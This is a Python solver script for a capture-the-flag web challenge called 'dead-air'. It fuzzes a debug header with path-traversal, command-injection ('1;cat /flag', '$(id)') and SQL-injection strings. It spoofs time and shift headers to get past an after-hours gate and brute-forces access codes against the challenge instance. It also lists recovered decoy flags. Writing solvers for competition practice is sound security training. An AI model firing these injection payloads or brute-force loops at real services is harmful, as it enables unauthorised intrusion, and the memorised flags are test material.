#!/usr/bin/env python3
"""
dead-air (AICA CTF 2026, Web 500) -- staged solver / prober.

The live instance is required: the real "vault" flag is only served by the
deck backend and is gated behind the station key / after-hours old deck.

Usage:
    python3 solve.py --url https://<instance>.sslip.io
    python3 solve.py --url https://... --header-scan
    python3 solve.py --url https://... --force-night
    python3 solve.py --url https://... --night-probe
    python3 solve.py --url https://... --brute-mode digits --prefix "CH3-" --suffix "-RESET"

Known decoy flags already recovered from the static tapes (NOT the real flag):
  - AICA{f4c70ry_d3f4ul75_0p3n_0nly_7h3_b4773ry_c0v3r}   (factory code)
  - AICA{bl00p3r_r33l_574rr1ng_y0u_4nd_4_d3bu6_h34d3r}   (X-Debug-Tape)
  - AICA{7h15_15_0nly_4_7357_c4rd_pl3453_574nd_by}       (tape 000 test card)
"""
import argparse
import itertools
import json
import re
import sys
import time

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

DECOYS = {
    "AICA{f4c70ry_d3f4ul75_0p3n_0nly_7h3_b4773ry_c0v3r}",
    "AICA{bl00p3r_r33l_574rr1ng_y0u_4nd_4_d3bu6_h34d3r}",
    "AICA{7h15_15_0nly_4_7357_c4rd_pl3453_574nd_by}",
}
FLAG_RE = re.compile(r"AICA\{[^}\r\n]{1,200}\}")


def flags_in(text):
    return [f for f in FLAG_RE.findall(text or "") if f not in DECOYS]


def banner(msg):
    print(f"\n=== {msg} ===", flush=True)


class Deck:
    def __init__(self, base, delay=0.0):
        self.base = base.rstrip("/")
        self.s = requests.Session()
        self.s.verify = False
        self.delay = delay

    def _sleep(self):
        if self.delay:
            time.sleep(self.delay)

    def status(self, headers=None, params=None):
        self._sleep()
        r = self.s.get(self.base + "/api/status", headers=headers or {},
                       params=params or {}, timeout=15)
        return r

    def play(self, code=None, headers=None, data=None):
        self._sleep()
        body = data if data is not None else {"code": code}
        t0 = time.time()
        r = self.s.post(self.base + "/api/play", json=body,
                        headers=headers or {}, timeout=15)
        return r, time.time() - t0

    def get(self, path, headers=None):
        self._sleep()
        return self.s.get(self.base + path, headers=headers or {}, timeout=15)


def show_status(d):
    r = d.status()
    print(f"HTTP {r.status_code}  x-deck={r.headers.get('x-deck')}  "
          f"x-station-time={r.headers.get('x-station-time')}")
    try:
        print(json.dumps(r.json(), indent=2))
    except Exception:
        print(r.text[:400])
    return r


def header_scan(d):
    """The HTML comment says X-Debug-Tape rolls the blooper reel.
    We try to select tape 0/2/3 (= Channel 3 vault?) and traversal / injection."""
    banner("X-Debug-Tape selector scan")
    vals = [str(i) for i in range(0, 21)]
    vals += ["000", "001", "002", "003", "0000", "vaul", "vault", "vault.tape",
             "night", "night.tape", "old", "old-deck", "station", "station-key",
             "key", "deck", "CH3", "channel3", "channel-3", "3.tape",
             "../tapes/003", "../../tapes/003", "../vault", "../../vault",
             "tapes/003", "/tapes/003", "file:///flag", "/etc/passwd",
             "1;id", "1|id", "$(id)", "`id`", "1&&id", "1;cat /flag",
             "1' OR '1'='1", "%00", "\x00"]
    codes = ["CH3-0000-RESET", "ZZZ"]
    found = set()
    for v in vals:
        for c in codes:
            try:
                r, _ = d.play(c, headers={"X-Debug-Tape": v})
            except Exception as e:
                print(f"  [err] {v!r}: {e}")
                continue
            txt = r.text
            new = flags_in(txt)
            tag = ""
            if new:
                tag = "  <-- NEW FLAG"
                found.update(new)
            if v in ("0", "1", "2", "3", "003", "vault", "night", "old") or new:
                print(f"  X-Debug-Tape={v!r:24} code={c:16} -> {r.status_code} {txt[:160]}{tag}")
    # also probe /api/status with selector
    for v in ["3", "003", "vault", "night", "old"]:
        try:
            r = d.status(headers={"X-Debug-Tape": v})
            new = flags_in(r.text)
            if new:
                found.update(new)
                print(f"  status X-Debug-Tape={v!r} NEW: {new}")
        except Exception:
            pass
    return found


def force_night(d):
    """Try to make the server report the night-operator / vault deck without
    waiting for station time 22:00."""
    banner("Force-night probes")
    cands = [
        {"params": {"time": "23:00:00"}},
        {"params": {"station_time": "23:00:00"}},
        {"params": {"clock": "23:00:00"}},
        {"params": {"after_hours": "1"}},
        {"params": {"night": "1"}},
        {"params": {"shift": "night operator"}},
        {"params": {"deck": "vault"}},
        {"headers": {"X-Station-Time": "23:00:00"}},
        {"headers": {"X-Time": "23:00:00"}},
        {"headers": {"X-Shift": "night operator"}},
        {"headers": {"X-Deck": "vault"}},
        {"headers": {"X-Night": "1"}},
        {"headers": {"X-Operator": "night"}},
    ]
    for c in cands:
        try:
            r = d.status(headers=c.get("headers"), params=c.get("params"))
            hdr = r.headers.get("x-deck")
            try:
                j = r.json()
            except Exception:
                j = {}
            if hdr and hdr != "front-desk" or j.get("shift", "").startswith("night"):
                print(f"  HIT {c}: x-deck={hdr} shift={j.get('shift')} {j}")
            else:
                print(f"  miss {c}: x-deck={hdr} shift={j.get('shift')}")
        except Exception as e:
            print(f"  err {c}: {e}")


def night_probe(d):
    """Once the deck is in night/vault mode, look for an oracle or new tapes."""
    banner("Night / vault behaviour probe")
    st = d.status()
    try:
        j = st.json()
    except Exception:
        j = {}
    print("shift:", j.get("shift"), "x-deck:", st.headers.get("x-deck"),
          "station_time:", j.get("station_time"))
    want = [
        "CH3-0000-RESET", "CH3-2200-NIGHT", "CH3-2200-0400", "CH3-2200-RESET",
        "AFTER HOURS", "AFTERHOURS", "AFTER-HOURS", "AFTERHOURS22", "NIGHT",
        "NIGHTOPERATOR", "NIGHT-OPERATOR", "VAULT", "STATIONKEY", "STATION-KEY",
        "STATION KEY", "PLAY", "TAPE003", "TAPE3", "003", "0003", "CH3-0003-RESET",
    ]
    # add current station time variants
    t = j.get("station_time", "00:00:00")
    hh, mm = t[:2], t[3:5]
    want += [f"{hh}{mm}", f"{hh}:{mm}", f"CH3-{hh}{mm}-RESET", f"CH3-{hh}{mm}"]
    baseline = None
    for c in want:
        r, dt = d.play(c)
        try:
            body = r.json()
            screen = body.get("screen")
        except Exception:
            body, screen = {}, None
        if baseline is None:
            baseline = (screen, round(dt, 3))
        new = flags_in(r.text)
        marker = " *FLAG*" if new else ""
        print(f"  {c!r:26} -> {screen} ({dt*1000:.0f}ms){marker}  {r.text[:120]}")
        if new:
            return set(new)
    # tape path probing
    for p in [f"/tapes/{i:03d}" for i in range(0, 21)] + ["/tapes/vault", "/tapes/night", "/vault", "/deck", "/old"]:
        r = d.get(p)
        new = flags_in(r.text)
        if r.status_code == 200 or new:
            print(f"  {p} -> {r.status_code} {len(r.content)}b {r.text[:80]!r}{' *FLAG*' if new else ''}")
        if new:
            return set(new)
    return set()


def brute(d, mode, prefix, suffix, start, end):
    banner(f"Brute force mode={mode} prefix={prefix!r} suffix={suffix!r}")
    charset = "0123456789"
    if mode == "digits":
        seq = (f"{i:0{len(str(end))}d}" for i in range(start, end + 1))
    elif mode == "hex":
        seq = (f"{i:0{len(str(end))}d}" for i in range(start, end + 1))
    else:
        seq = (str(i) for i in range(start, end + 1))
    for mid in seq:
        code = f"{prefix}{mid}{suffix}"
        try:
            r, _ = d.play(code)
        except Exception as e:
            print("  err:", e)
            continue
        new = flags_in(r.text)
        if new:
            print(f"  HIT {code} -> {new}")
            return new
        if int(mid) % 500 == 0:
            print(f"  ... {code}  {r.text[:60]}", flush=True)
    return set()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True)
    ap.add_argument("--delay", type=float, default=0.0)
    ap.add_argument("--header-scan", action="store_true")
    ap.add_argument("--force-night", action="store_true")
    ap.add_argument("--night-probe", action="store_true")
    ap.add_argument("--all", action="store_true", help="header-scan + force-night + night-probe")
    ap.add_argument("--brute-mode", choices=["digits", "range"], default=None)
    ap.add_argument("--prefix", default="")
    ap.add_argument("--suffix", default="")
    ap.add_argument("--start", type=int, default=0)
    ap.add_argument("--end", type=int, default=9999)
    args = ap.parse_args()

    d = Deck(args.url, delay=args.delay)
    banner("Target status")
    try:
        show_status(d)
    except Exception as e:
        print("TARGET UNREACHABLE:", e)
        sys.exit(2)

    found = set()
    if args.all or args.header_scan:
        found |= header_scan(d)
    if args.all or args.force_night:
        force_night(d)
    if args.all or args.night_probe:
        found |= night_probe(d)
    if args.brute_mode:
        found |= brute(d, args.brute_mode, args.prefix, args.suffix, args.start, args.end)

    if found:
        for f in sorted(found):
            print(f"[+] FLAG: {f}")
    else:
        print("[-] No new (non-decoy) flag recovered in this pass.")


if __name__ == "__main__":
    main()
